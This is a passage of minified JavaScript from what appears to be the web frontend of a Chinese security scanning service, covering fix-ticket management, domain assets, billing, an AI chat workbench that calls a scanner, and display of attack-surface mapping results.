selected":"")+">已修复</option>",o+='<option value="failed"'+(t.status==="failed"?" selected":"")+">修复失败</option>",o+='<option value="rolled_back"'+(t.status==="rolled_back"?" selected":"")+">已回滚</option>",o+='<option value="ignored"'+(t.status==="ignored"?" selected":"")+">已忽略</option>",o+="</select>",o+='<button class="ticket-btn primary" data-action="verify" data-id="'+t.id+'">复测验证</button>',o+='<button class="ticket-btn secondary" data-action="open-fixer" data-id="'+t.id+'">去修复器</button>',o+='<button class="ticket-btn secondary" data-action="open-report" data-id="'+t.id+'">回到报告</button>',o+='<button class="ticket-btn secondary" data-action="copy-summary" data-id="'+t.id+'">复制摘要</button>',o+='<button class="ticket-btn secondary" data-action="edit-owner" data-id="'+t.id+'">负责人</button>',o+='<button class="ticket-btn secondary" data-action="edit-collaborators" data-id="'+t.id+'">分派协同</button>',o+='<button class="ticket-btn secondary" data-action="edit-notes" data-id="'+t.id+'">备注</button>',o+='<button class="ticket-btn secondary" data-action="export-ticket" data-id="'+t.id+'">导出工单</button>',o+='<button class="ticket-btn danger" data-action="delete" data-id="'+t.id+'">删除</button>',o+="</div>",i.innerHTML=o,bl(t.id),document.querySelectorAll(".ticket-row").forEach(function(l){l.classList.toggle("selected",parseInt(l.dataset.id)===e)})}function tn(){let e=document.querySelectorAll(".ticket-checkbox:checked"),t=document.getElementById("ticket-selected-count");t&&(t.textContent="已选 "+e.length+" 项")}function Tr(e){let t=e?e.checked:!1;document.querySelectorAll(".ticket-checkbox").forEach(function(i){i.checked=t}),document.querySelectorAll('[data-action="toggle-select-all"]').forEach(function(i){i.checked=t}),tn()}function nn(){let e=[];return document.querySelectorAll(".ticket-checkbox:checked").forEach(function(t){e.push(parseInt(t.value,10))}),e}function ol(e){let t=nn();if(t.length===0){z("请先选择工单","error");return}Ko(t,e).then(function(){return z("已批量更新 "+t.length+" 个工单","success"),et()}).catch(function(i){ve(i,"批量更新失败: "+i.message)})}function ll(){let e=nn();if(e.length===0){z("请先选择工单","error");return}confirm("确定删除选中的 "+e.length+" 个工单？")&&Yo(e).then(function(){return z("已批量删除 "+e.length+" 个工单","success"),et()}).catch(function(t){ve(t,"批量删除失败: "+t.message)})}function dl(){let e=nn();if(e.length===0){z("请先选择工单","error");return}let i=xe.getState().tickets.filter(function(n){return e.indexOf(n.id)!==-1}),s=Cr(i);const r=new Blob([s],{type:"text/plain;charset=utf-8"}),a=URL.createObjectURL(r),o=document.createElement("a");o.href=a,o.download="ticket-summary-"+new Date().toISOString().slice(0,10)+".txt",document.body.appendChild(o),o.click(),o.remove(),setTimeout(function(){URL.revokeObjectURL(a)},1e3),z("已导出 "+e.length+" 个工单摘要","success")}function cl(e,t){Zo(e,t).then(function(){return z("状态已更新","success"),et().then(function(){Et(e)})}).catch(function(i){ve(i,"更新失败: "+i.message)})}function pl(e){confirm("确定删除该工单？")&&Jo(e).then(function(){z("工单已删除","success");let t=document.getElementById("ticket-detail-panel");return t&&(t.innerHTML='<div class="ticket-detail-empty">选择左侧工单查看详情</div>'),et()}).catch(function(t){ve(t,"删除失败: "+t.message)})}function ul(e){let t=ut(e),i=prompt("编辑备注:",t&&t.notes?t.notes:"");i!==null&&Vo(e,i).then(function(){return z("备注已保存","success"),et().then(function(){Et(e)})}).catch(function(s){ve(s,"保存失败: "+s.message)})}function fl(e){let t=ut(e),i=xe.getState(),s=Array.isArray(i.ticketCollaborators)?i.ticketCollaborators:[],r=s.length?`
可选成员: `+s.join(" / "):"",a=prompt("设置负责人:"+r,t&&t.owner?t.owner:"");a!==null&&Go(e,a).then(function(){return z("负责人已更新","success"),et().then(function(){Et(e)})}).catch(function(o){ve(o,"更新失败: "+o.message)})}function gl(e){let t=ut(e),i=xe.getState(),s=Array.isArray(i.ticketCollaborators)?i.ticketCollaborators:[],r=s.length?`
可选成员: `+s.join(" / "):"",a=prompt("设置处理人:"+r,t&&t.assignee?t.assignee:"");if(a===null)return;let o=prompt("设置复核人:"+r,t&&t.reviewer?t.reviewer:"");o!==null&&Xo(e,{assignee:a,reviewer:o}).then(function(){return z("协同分派已更新","success"),et().then(function(){Et(e)})}).catch(function(n){ve(n,"更新失败: "+n.message)})}function Lr(e){let t=ut(e);if(t){try{t.url&&window.localStorage&&localStorage.setItem("vs_fixer_ticket",JSON.stringify({ticket_id:t.id,scan_id:t.scan_id||null,url:t.url,finding_name:t.finding_name||"",finding_type:t.finding_type||"",severity:t.severity||"low"}))}catch{}typeof window.navigateTo=="function"?window.navigateTo("fixer"):window.location.hash="#page-fixer"}}function vl(e){ut(e)&&(typeof window.navigateTo=="function"?window.navigateTo("home"):window.location.hash="#page-home")}function hl(e){let t=ut(e);if(!t)return;let i=Cr([t])+`
备注: `+(t.notes||"");Pt(i).then(function(){z("工单摘要已复制")})}function ml(e){el(e,"markdown").then(function(t){return t.blob().then(function(i){const s=URL.createObjectURL(i),r=document.createElement("a");r.href=s,r.download="fix-ticket-"+e+".md",document.body.appendChild(r),r.click(),r.remove(),setTimeout(function(){URL.revokeObjectURL(s)},1e3),z("工单导出已开始","success")})}).catch(function(t){ve(t,"导出失败")})}function bl(e){let t=document.getElementById("ticket-timeline-"+e),i=document.getElementById("ticket-activity-"+e);t&&me("/api/fix-tickets/"+e+"/timeline").then(function(s){let r=s&&s.data?s.data:s;if(!r||!r.timeline){t.innerHTML='<div class="ticket-timeline-empty">暂无时间线数据</div>',i&&(i.innerHTML='<div class="ticket-timeline-empty">暂无操作记录</div>');return}let a='<div class="ticket-timeline-steps">';r.timeline.forEach(function(n,l){let u="step-"+n.status,g={done:"✓",doing:"●",pending:"○",failed:"✗",rolled_back:"↩"}[n.status]||"○";a+='<div class="ticket-timeline-step '+u+'">',a+='<div class="ticket-timeline-icon">'+g+"</div>",a+='<div class="ticket-timeline-content">',a+='<div class="ticket-timeline-label">'+k(n.label)+"</div>",n.time&&(a+='<div class="ticket-timeline-time">'+k(n.time)+"</div>"),a+="</div></div>",l<r.timeline.length-1&&(a+='<div class="ticket-timeline-line"></div>')}),a+="</div>",t.innerHTML=a;let o=t.parentElement?t.parentElement.parentElement.querySelector(".ticket-closure-card"):null;if(o&&r.ticket){let n=en(r.ticket,r.timeline);o.innerHTML='<div class="ticket-closure-title">闭环摘要</div><div class="ticket-closure-headline">'+k(n.headline)+'</div><div class="ticket-closure-progress">'+k(n.progressText)+"</div>"+(n.latestTime?'<div class="ticket-closure-progress">最近进展：'+k(n.latestTime)+"</div>":"")+(n.failedLabel?'<div class="ticket-closure-progress">当前阻塞：'+k(n.failedLabel)+"</div>":"")+'<div class="ticket-closure-next">下一步：'+k(n.nextStep)+"</div>"}if(i){let n=Array.isArray(r.activities)?r.activities:[];n.length===0?i.innerHTML='<div class="ticket-timeline-empty">暂无操作记录</div>':i.innerHTML=n.map(function(l){let u=l.event_type==="note"?"备注更新":l.event_type==="owner"?"负责人调整":l.event_type==="assignee"?"处理人调整":l.event_type==="reviewer"?"复核人调整":"状态流转",g=l.note?'<div class="ticket-activity-note">'+k(l.note)+"</div>":"";return'<div class="ticket-activity-item"><div class="ticket-activity-head"><span class="ticket-activity-type">'+u+'</span><span class="ticket-activity-time">'+k(l.created_at||"")+"</span></div>"+g+"</div>"}).join("")}}).catch(function(s){let r=ye(s)?"登录后可查看处理记录":"加载失败";t.innerHTML='<div class="ticket-timeline-empty">'+r+"</div>",i&&(i.innerHTML='<div class="ticket-timeline-empty">'+r+"</div>")})}function yl(e){if(!confirm("确定对工单 #"+e+" 复测验证？系统会重新扫描并对比修复效果。"))return;let t=document.querySelector('.ticket-detail-actions [data-action="verify"][data-id="'+e+'"]');t&&(t.textContent="验证中...",t.disabled=!0),Qo(e).then(function(i){if(di(i)){z(ii(i),"error"),je();return}if(i&&i.success){let s=i.status==="fixed"?"复测通过：漏洞已修复！":"复测完成：漏洞仍存在";return z(s,i.status==="fixed"?"success":"warning"),je(),i.status==="fixed"&&setTimeout(function(){Lr(e)},300),et().then(function(){Et(e)})}else z("验证失败："+(i&&i.error?i.error:"未知错误"),"error")}).catch(function(i){ve(i,"验证请求失败")}).finally(function(){t&&(t.textContent="复测验证",t.disabled=!1)})}function rn(e){if(!e)return"未知错误";if(typeof e.error=="string"&&e.error)return e.error;if(typeof e.detail=="string"&&e.detail)return e.detail;if(typeof e.message=="string"&&e.message)return e.message;if(Array.isArray(e.detail)&&e.detail.length>0){let t=e.detail.map(function(i){return i&&typeof i.msg=="string"?i.msg:i&&typeof i=="string"?i:""}).filter(Boolean);if(t.length>0)return t.join("；")}return"未知错误"}let tt=[];function gi(){if(!le()){Sn();return}Is().then(function(e){e&&e.assets?(tt=e.assets,Si(tt)):(tt=[],Si(tt))}).catch(function(e){if(ye(e)){tt=[],Sn();return}z("加载资产失败: "+e.message,"error"),tt=[],Si(tt)})}function Sn(){On("asset-list",""),$e("asset-empty","block");let e=document.getElementById("asset-empty");e&&(e.innerHTML='<div class="ticket-empty-icon"></div><p>请先登录查看资产</p><p class="ticket-empty-hint">登录后管理您的域名资产</p>')}function Si(e){let t=document.getElementById("asset-list"),i=document.getElementById("asset-empty");if(!t)return;if(!e||e.length===0){t.innerHTML="",i&&(i.style.display="block",i.innerHTML='<div class="ticket-empty-icon"></div><p>暂无资产</p><p class="ticket-empty-hint">添加您的第一个域名资产，开始安全扫描</p>');return}i&&(i.style.display="none");let s='<div class="asset-table-wrap"><table class="asset-table">';s+="<thead><tr><th>域名</th><th>负责人</th><th>验证状态</th><th>评分</th><th>操作</th></tr></thead><tbody>",e.forEach(function(r){let a=r.verified||!1,o=a?"verified":"pending",n=a?"已验证":"待人工复核",l=r.score,u="high";l==null?(l="-",u=""):l<50?u="low":l<75&&(u="medium"),s+="<tr>",s+='<td data-label="域名"><div class="asset-domain">'+k(r.domain||"")+'</div><div class="asset-meta">'+k(r.description||"")+"</div></td>",s+='<td data-label="负责人">'+k(r.owner||"-")+"</td>",s+='<td data-label="验证状态"><span class="asset-badge '+o+'">'+n+"</span></td>",s+='<td data-label="评分"><div class="asset-score '+u+'">'+l+"</div></td>",s+='<td data-label="操作"><div class="asset-actions">',s+='<button class="asset-btn primary" onclick="scanAsset('+r.id+", '"+_e(r.domain||"")+`')">扫描</button>`,s+='<button class="asset-btn secondary" onclick="editAsset('+r.id+')">编辑</button>',s+='<button class="asset-btn danger" onclick="deleteAsset('+r.id+')">删除</button>',s+="</div></td>",s+="</tr>"}),s+="</tbody></table></div>",t.innerHTML=s}function xl(){let e=document.getElementById("team-name").value.trim();if(!e){z("请输入团队名","error");return}fe("/api/teams",{method:"POST",body:JSON.stringify({name:e})}).then(function(t){return t.json()}).then(function(t){t.id||t.team_id?(z("团队已创建","success"),window.loadEvolution&&window.loadEvolution()):z("创建失败: "+JSON.stringify(t),"error")}).catch(function(t){ve(t,"创建失败: "+t.message)})}function wl(){let e=document.getElementById("asset-domain").value.trim(),t=document.getElementById("asset-owner").value.trim(),i=document.getElementById("asset-description").value.trim(),s=document.getElementById("asset-form-error");if(!e){s&&(s.textContent="请输入域名",s.style.display="block");return}s&&(s.style.display="none"),Ts({domain:e,owner:t,description:i}).then(function(r){if(r.id||r.asset_id)z("资产添加成功","success"),document.getElementById("asset-domain").value="",document.getElementById("asset-owner").value="",document.getElementById("asset-description").value="",gi();else{let a=rn(r)||"添加失败";s&&(s.textContent=a,s.style.display="block")}}).catch(function(r){if(ye(r)){ve(r);return}s&&(s.textContent="添加失败: "+r.message,s.style.display="block")})}function kl(e){let t=tt.find(function(a){return a.id===e});if(!t)return;let i=prompt("修改域名:",t.domain||"");if(i===null)return;let s=prompt("修改负责人:",t.owner||"");if(s===null)return;let r=prompt("修改描述:",t.description||"");r!==null&&Ls(e,{domain:i.trim(),owner:s.trim(),description:r.trim()}).then(function(a){a.id||a.success?(z("资产更新成功","success"),gi()):z(rn(a)||"更新失败","error")}).catch(function(a){ve(a,"更新失败: "+a.message)})}function _l(e){confirm("确定要删除此资产吗？")&&As(e).then(function(t){t&&t._status&&t._status<300?(z("资产已删除","success"),gi()):z(rn(t)||"删除失败","error")}).catch(function(t){ve(t,"删除失败: "+t.message)})}function Sl(e,t){if(!t)return;let i=t;/^https?:\/\//i.test(i)||(i="https://"+i),document.getElementById("scan-url").value=i,window.navigateTo&&window.navigateTo("scan"),window.startScanDirect&&window.startScanDirect()}const Ar=(...e)=>typeof window.navigateTo=="function"&&window.navigateTo(...e),sn=()=>typeof window.updateUserCredits=="function"&&window.updateUserCredits();function Br(e){return e==null?"--":"¥"+(e/100).toFixed(2)}function El(e){if(e==null)return"--";let t=parseInt(e,10);return isNaN(t)?String(e):t.toLocaleString("zh-CN")}function zl(e){let t=parseInt(e&&e.credits,10),i=parseInt(e&&e.price_cents,10);return!t||!i?"--":(i/t/100).toFixed(2)}function Cl(e){if(!e||!e.length)return null;let t=null,i=Number.POSITIVE_INFINITY;return e.forEach(function(s){let r=parseInt(s.credits,10),a=parseInt(s.price_cents,10);if(!r||!a)return;let o=a/r;o<i&&(i=o,t=s.id)}),t}function Il(e,t){return e.id===t?"推荐":(e.name||"").includes("企业")?"企业版":(e.name||"").includes("专业")?"专业版":(e.name||"").includes("标准")?"标准版":(e.name||"").includes("体验")?"体验版":""}function Tl(e){const t=(e.name||"").toLowerCase();return t.includes("企业")?"团队采购 / 扩容":t.includes("专业")?"安全运营 / 交付":t.includes("标准")?"日常扫描 / 复测":t.includes("体验")?"入门起步":"个人 / 试点使用"}function Ll(e){const t=parseInt(e&&e.credits,10)||0;return t>=1e3?"企业采购":t>=500?"专业运营":t>=100?"标准使用":"入门起步"}function Al(e){return{mock:"开发环境通道",stripe:"Stripe",alipay:"支付宝",wechat:"微信支付"}[e]||e}function Bl(e){return{pending:"待支付",paid:"已到账",failed:"失败",cancelled:"已取消"}[e]||e}function Or(){if(!le()){z("请先登录后再查看服务套餐","warn"),Ar("profile");return}Ol(),Nt(),Fl()}function Ol(){let e=document.getElementById("billing-plans-list");e&&(e.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在加载服务套餐...</div>',Us().then(function(t){let i=t&&t.data&&t.data.plans||t&&t.plans||[];if(!i.length){e.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">暂无可用服务套餐</div>';return}let s=Cl(i),r='<div style="display:flex;flex-direction:column;gap:12px">';r+='<div style="display:flex;flex-wrap:wrap;gap:10px;padding:12px 14px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px;color:var(--text-secondary)">',r+="<div>• 所有订单都会进入服务记录，便于财务对账与追踪</div>",r+="<div>• 额度可立即用于体检、复测、修复验证、报告导出和审计留痕</div>",r+="<div>• 生产环境默认仅开放真实支付；开发环境可用通道</div>",r+="</div>",r+='<div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(220px,1fr));gap:12px">',i.forEach(function(a){let o=a.id===s,n=Il(a,s),l=o?"var(--warning)":"var(--border)",u=o?"0 0 0 1px rgba(240,167,50,0.35)":"none";r+='<div style="background:var(--bg);border:1px solid '+l+";box-shadow:"+u+';border-radius:2px;padding:14px;display:flex;flex-direction:column;gap:8px;position:relative">',n&&(r+='<div style="position:absolute;top:10px;right:10px;background:'+(o?"var(--warning)":"var(--primary)")+';color:#fff;font-size:11px;font-weight:700;padding:3px 8px;border-radius:999px">'+k(n)+"</div>"),r+='<div style="font-size:15px;font-weight:700">'+k(a.name)+"</div>",r+='<div style="font-size:12px;color:var(--text-secondary);min-height:34px">'+k(a.description||"")+"</div>",r+='<div style="font-size:22px;font-weight:700;color:var(--warning)">'+Br(a.price_cents)+"</div>",r+='<div style="font-size:13px;color:var(--text-secondary)">含 <strong style="color:var(--text)">'+El(a.credits)+"</strong> 积分</div>",r+='<div style="font-size:12px;color:var(--text-secondary)">约 <strong style="color:var(--text)">'+zl(a)+" 元/积分</strong></div>",r+='<div style="font-size:12px;color:var(--text-secondary)">适合：'+k(Tl(a))+"</div>",r+='<div style="font-size:12px;color:var(--text-secondary)">可用于：扫描 / 复扫 / 报告 / 工单 / 审计</div>',r+='<div style="font-size:12px;color:var(--text-secondary)">权限：'+k(Ll(a))+"</div>",r+='<button class="fixer-btn primary" style="width:100%;margin-top:auto" onclick="buyPlan('+a.id+', event)">立即购买</button>',r+="</div>"}),r+="</div>",r+='<div style="padding:12px 14px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px;color:var(--text-secondary);line-height:1.7">',r+='<div style="font-weight:700;color:var(--text);margin-bottom:4px">购买后流程</div>',r+="<div>1. 选择套餐并完成支付 → 2. 积分立即到账 → 3. 直接进入扫描或复扫 → 4. 结果会进入报告、工单和审计 → 5. 可按项目或团队需求继续升级。</div>",r+="</div>",r+='<div style="margin-top:12px;padding:12px 14px;background:rgba(75,110,175,0.08);border:1px solid rgba(75,110,175,0.2);border-radius:2px;font-size:12px;color:var(--text-secondary);line-height:1.7">',r+='<div style="font-weight:700;color:var(--primary);margin-bottom:4px">交付前确认</div>',r+="<div>建议上线前重点确认：支付回调签名、积分扣减日志、权限分层、导出权限、审计日志留存，以及客户能否看懂套餐价值与结果证据。</div>",r+="</div>",e.innerHTML=r}).catch(function(t){e.innerHTML='<div style="text-align:center;padding:20px;color:var(--danger)">加载套餐失败</div>'}))}function Ml(e,t){if(t&&t.stopPropagation(),!le()){z("请先登录","warn"),Ar("profile");return}let i="mock";window.__STRIPE_PUBLISHABLE_KEY__&&(i="stripe");let s=(window.__PUBLIC_BASE_URL__||window.location.origin).replace(/\/$/,"");qs({plan_id:e,provider:i,success_url:s+"/billing?status=success",cancel_url:s+"/billing?status=cancel"}).then(function(r){if(!r||!r.success){z(We(r)||"创建订单失败","error");return}r.data&&r.data.checkout_url?window.location.href=r.data.checkout_url:r.data&&r.data.transaction_id?(z("支付成功，积分已到账","success"),sn(),Nt()):z("订单状态异常","error")}).catch(function(r){ve(r,"购买失败："+(r.message||"网络错误"))})}function Nt(e){e=parseInt(e,10)||1;let t=10,i=(e-1)*t,s=document.getElementById("billing-records-list");s&&(s.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取充值记录...</div>',Zs(t,i).then(function(r){let a=r&&r.data&&r.data.records||r&&r.records||[],o=r&&r.data&&r.data.total||r&&r.total||a.length,n=r&&r.meta||{},l=n.limit||t,u=n.offset||i,g=Math.floor(u/l)+1,c=Math.max(1,Math.ceil(o/l));Rl(a),$i("billing-records-pagination",g,c,function(p){Nt(p)}),$e("billing-records-pagination",c>1?"flex":"none")}).catch(function(r){s.innerHTML=ye(r)?'<div style="text-align:center;padding:20px;color:var(--text-secondary)">登录后可查看充值记录</div>':'<div style="text-align:center;padding:20px;color:var(--danger)">读取充值记录失败</div>'}))}function Rl(e){let t=document.getElementById("billing-records-list");if(!t)return;if(!e||!e.length){t.innerHTML='<div style="text-align:center;padding:24px;color:var(--text-secondary)">暂无服务记录</div>';return}let i='<div style="display:flex;flex-direction:column;gap:8px">';e.forEach(function(s){let r=s.amount_cents?Br(s.amount_cents):"免费",a=s.status==="paid"?"var(--success)":s.status==="pending"?"var(--warning)":"var(--danger)";i+='<div style="display:flex;align-items:center;justify-content:space-between;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px">',i+="<div>",i+='<div style="font-size:13px;font-weight:600">'+k(s.plan_name||"充值")+"</div>",i+='<div style="font-size:11px;color:var(--text-secondary);margin-top:2px">'+li(s.created_at)+" · "+Al(s.payment_provider)+"</div>",i+="</div>",i+='<div style="text-align:right">',i+='<div style="font-size:13px;font-weight:700">'+r+"</div>",i+='<div style="font-size:11px;color:'+a+';margin-top:2px">'+Bl(s.status)+"</div>",i+="</div></div>"}),i+="</div>",t.innerHTML=i}function Fl(){let e=new URLSearchParams(window.location.search),t=e.get("status"),i=e.get("transaction_id");if(!(!t&&!i)){if(t==="cancel"){z("支付已取消","warn"),En();return}i?(z("正在确认支付结果...","success"),Pl(i)):t==="success"&&(z("支付成功","success"),sn(),Nt()),En()}}function En(){try{let e=new URL(window.location.href);e.searchParams.delete("status"),e.searchParams.delete("transaction_id"),window.history.replaceState({},"",e.toString())}catch{}}function Pl(e){let t=0,i=10,s=setInterval(function(){t++,Ws(e).then(function(r){let a=r&&r.data||r;if(a&&a.status==="paid"){clearInterval(s),z("支付成功，积分已到账","success"),sn(),Nt();return}t>=i&&(clearInterval(s),z("支付结果确认超时，请稍后刷新查看","warn"))}).catch(function(){t>=i&&clearInterval(s)})},2e3)}function Hl(){typeof window<"u"&&(window.buyPlan=Ml,window.loadBillingPage=Or)}let Je=null,Ei=!1;function Mi(e){let t=k(e||"");return t=t.replace(/```([\s\S]*?)```/g,(i,s)=>`<pre><code>${s}</code></pre>`),t=t.replace(/`([^`]+)`/g,"<code>$1</code>"),t=t.replace(/\*\*([^*]+)\*\*/g,"<strong>$1</strong>"),t}function ft(){return document.getElementById("wb-chat")}function jl(){return document.getElementById("wb-session-list")}function vi(){const e=ft();e&&(e.innerHTML='<div class="wb-empty"><h3>让安全体检，从对话开始</h3><p>描述你想检测的目标，AI 会调用扫描器完成体检、解读结果、给出修复建议。</p><p style="font-size:12px;color:#64748b;margin-top:10px">试试：「帮我扫描 example.com」「查一下 SCAN-xxx 的进度」「我最近的扫描」</p></div>')}function Ve(e,t){const i=ft();if(!i)return"";const s=document.createElement("div");s.className="wb-msg "+(e==="user"?"user":""),s.innerHTML='<div class="wb-avatar">'+(e==="user"?"我":"AI")+'</div><div class="wb-bubble"></div>',i.appendChild(s);const r=s.querySelector(".wb-bubble");return r.innerHTML=Mi(t),i.scrollTop=i.scrollHeight,r}function Nl(e,t,i){const s=ft();if(!s)return;const r=document.createElement("div");r.className="wb-msg",r.innerHTML='<div class="wb-avatar">AI</div><div class="wb-bubble"></div>',s.appendChild(r);const a=r.querySelector(".wb-bubble");let o={start_scan:"发起扫描",check_scan:"查询进度",list_scans:"读取历史",get_findings:"获取发现"}[e]||e,n="";if(i)if(i.ok===!1)n="❌ "+k(i.error||"失败");else if(e==="start_scan")n="✅ 已提交任务 <code>"+k(i.task_id)+"</code> → "+k(i.url);else if(e==="check_scan"){const l=i.result;n=l?"✅ 完成："+(l.score!=null?l.score+"分 / ":"")+k(l.risk_level||"")+"，"+(l.findings_count||0)+" 项发现":"⏳ "+k(i.status||"")+" "+(i.progress||0)+"%"}else e==="list_scans"?n="📋 "+(i.total||0)+" 条扫描记录":e==="get_findings"?n="🔍 "+(i.findings?i.findings.length:0)+" 项发现":n=k(JSON.stringify(i).slice(0,120));a.innerHTML='<div class="wb-tool-card"><span class="wb-tool-name">🔧 '+k(o)+"</span>"+(t&&Object.keys(t).length?" <code>"+k(JSON.stringify(t))+"</code>":"")+'<div style="margin-top:4px">'+n+"</div></div>",s.scrollTop=s.scrollHeight}async function wt(){const e=jl();if(e)try{const t=await me("/api/wb/sessions");if(!t||!t.success){e.innerHTML='<div style="padding:10px;color:#64748b;font-size:12px">登录后使用</div>';return}const i=t.sessions||[];if(!i.length){e.innerHTML='<div style="padding:10px;color:#64748b;font-size:12px">暂无对话</div>';return}e.innerHTML="",i.forEach(s=>{const r=document.createElement("div");r.className="wb-session-item"+(s.id===Je?" active":"");const a=k(s.title||"新对话"),o=(s.title||"新对话").trim(),n=(s.last_msg||"").trim(),l=n&&n!==o?k(n.slice(0,22)):"";r.innerHTML='<div class="wb-sess-title" title="'+a+'">'+a+'</div><div class="wb-sess-meta"><span>'+l+'</span><span class="wb-sess-del" data-id="'+s.id+'" title="删除">✕</span></div>',r.addEventListener("click",u=>{if(u.target.classList.contains("wb-sess-del")){u.stopPropagation(),$l(s.id);return}Dl(s.id)}),e.appendChild(r)})}catch(t){e.innerHTML='<div style="padding:10px;color:#64748b;font-size:12px">'+(ye(t)?"登录后使用":"加载失败")+"</div>"}}async function Dl(e){Je=e,await wt();const t=ft();t&&(t.innerHTML="");try{const i=await me("/api/wb/sessions/"+e+"/messages"),s=i&&i.messages||[];if(!s.length){vi();return}s.forEach(r=>Ve(r.role,r.content))}catch(i){Ve("assistant",ye(i)?"登录已过期，请重新登录后继续。":"加载历史失败："+i.message)}}async function $l(e){if(confirm("删除这个对话？")){if(await ci("/api/wb/sessions/"+e),Je===e){Je=null;const t=ft();t&&(t.innerHTML=""),vi()}await wt()}}async function Ul(){Je=null;const e=ft();e&&(e.innerHTML=""),vi(),await wt();const t=document.getElementById("wb-input");t&&t.focus()}async function ql(){const e=document.getElementById("wb-status");if(e)try{const t=await me("/api/ai/status");t&&t.llm_enabled&&t.api_key_configured?(e.textContent="已连接 LLM · "+(t.provider||"")+" / "+(t.model||""),e.style.color="#4ade80"):(e.textContent="本地规则模式（未配置 LLM Key，仍可扫描）",e.style.color="#fbbf24")}catch{e.textContent="状态未知"}}async function zn(){if(Ei)return;const e=document.getElementById("wb-input");if(!e)return;const t=e.value.trim();if(!t)return;if(!le()){Ve("assistant","请先登录后使用 AI 工作台。");return}Ei=!0;const i=document.getElementById("wb-send");i&&(i.disabled=!0,i.textContent="生成中…"),e.value="",Ve("user",t);let s=null,r="";try{const a=await fetch(Pn+"/api/wb/chat",{method:"POST",headers:Nn(),body:JSON.stringify({session_id:Je,message:t})});if(a.status===401)throw Ve("assistant","登录已过期，请重新登录后再继续。"),new Error("unauthorized");if(!a.ok||!a.body)throw Ve("assistant","请求失败（"+a.status+"）"),new Error("status "+a.status);const o=a.body.getReader(),n=new TextDecoder;let l="";for(;;){const{done:u,value:g}=await o.read();if(u)break;l+=n.decode(g,{stream:!0});let c;for(;(c=l.indexOf(`

`))>=0;){const p=l.slice(0,c);l=l.slice(c+2);const v=p.split(`
`).find(h=>h.startsWith("data:"));if(!v)continue;let b;try{b=JSON.parse(v.slice(5).trim())}catch{continue}if(b.type==="session"&&!Je)Je=b.session_id,wt();else if(b.type==="tool")b.result&&Nl(b.tool,b.args,b.result);else if(b.type==="delta"){s||(s=Ve("assistant","")),r+=b.text,s.innerHTML=Mi(r);const h=ft();h&&(h.scrollTop=h.scrollHeight)}else b.type==="error"&&(s||(s=Ve("assistant","")),r+=`
⚠️ `+(b.message||""),s.innerHTML=Mi(r))}}}catch(a){!s&&a.message!=="unauthorized"&&Ve("assistant","请求失败："+a.message)}finally{Ei=!1,i&&(i.disabled=!1,i.textContent="发送"),wt()}}function Wl(){const e=document.getElementById("wb-input"),t=document.getElementById("wb-send"),i=document.getElementById("wb-new-session");e&&t&&i&&(e._wbBound||(e._wbBound=!0,t.addEventListener("click",zn),i.addEventListener("click",Ul),e.addEventListener("keydown",s=>{s.key==="Enter"&&!s.shiftKey&&(s.preventDefault(),zn())}))),Je||vi(),wt(),ql(),e&&e.focus()}let Cn=!1;function Zl(){if(Cn)return;const e=document.getElementById("sf-run");e&&(e.addEventListener("click",Vl),Cn=!0)}async function Vl(){const e=document.getElementById("sf-url").value.trim(),t=document.getElementById("sf-auth").checked,i=document.getElementById("sf-status"),s=document.getElementById("sf-run");if(!e){i.textContent="请输入目标 URL";return}s.disabled=!0,s.textContent="测绘中…",i.textContent="正在探测子域、端口与敏感路径（可能需要数秒）…";try{const r=await we("/api/attack-surface/scan",{url:e,authorized:t});if(r&&r.success){Gl(r.surface);const a=(r.surface.errors||[]).length;i.textContent=a?`测绘完成（${a} 项跳过）`:"测绘完成"}else i.textContent="失败："+(We(r)||"未知错误")}catch(r){i.textContent=ye(r)?"登录已过期，请重新登录后再测绘":"请求失败："+(r&&r.message?r.message:"网络错误")}finally{s.disabled=!1,s.textContent="开始测绘"}}function Gl(e){document.getElementById("sf-result").style.display="block";const t=document.getElementById("sf-about");t&&(t.style.display="none");const i=document.getElementById("sf-sub");document.getElementById("sf-cnt-sub").textContent=e.summary.subdomain_count,i.innerHTML=(e.subdomains||[]).length?e.subdomains.map(l=>`<div class="sf-row-item"><span>${rt(l.name)}</span><span class="sf-tag">${rt(l.source)}${l.ip?" · "+rt(l.ip):""}</span></div>`).join(""):'<div class="sf-empty">未发现子域</div>';const s=(e.ports||[]).filter(l=>l.open),r=document.getElementById("sf-port");document.getElementById("sf-cnt-port").textContent=e.summary.open_port_count,r.innerHTML=s.length?s.map(l=>`<div class="sf-row-item"><span>${l.port}/${rt(l.service)}</span><span class="sf-tag open">open</span></div>`).join(""):'<div class="sf-empty">无常见端口开放</div>';const a=document.getElementById("sf-path");document.getElementById("sf-cnt-path").textContent=e.summary.exposed_path_count,a.innerHTML=(e.paths||[]).length?e.paths.map(l=>`<div class="sf-row-item"><span>${rt(l.path)}</span><span class="sf-tag">${l.status}</span></div>`).join(""):'<div class="sf-empty">无敏感路径暴露</div>';const o=document.getElementById("sf-fp"),n=(e.ports||[]).filter(l=>l.fingerprint);o.innerHTML=n.length?n.map(l=>`<div class="sf-row-item"><span>:${l.port}</span><span>${rt(l.fingerprint.server||"")} ${rt(l.fingerprint.title||"")}</span></div>`).join(""):'<div class="sf-empty">无指纹信息</div>'}function rt(e){return String(e??"").replace(/[&<>"']/g,t=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"})[t])}let In=!1,Ke=[],Ri={total:0,by_category:{}},Ce=null,dt={},ei=0,Ot=[];const Xl={入门:"easy",进阶:"medium",高级:"hard"};function Le(e){return String(e??"").replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;")}function Y(e){return document.getElementById(e)}function Ee(e,t){const i=Y("lab-status");i&&(i.textContent=e,i.classList.remove("ok","bad"),t&&i.classList.add(t))}function hi(e,t){return ye(e)?"登录已过期，请重新登录":t+"："+(e.message||"未知错误")}function Jl(){var e,t,i,s,r,a,o,n,l,u,g,c,p,v,b,h,m;In||Y("lab-list")&&((e=Y("lab-refresh"))==null||e.addEventListener("click",()=>{Fi(),ji()}),(t=Y("lab-list"))==null||t.addEventListener("click",y=>{const 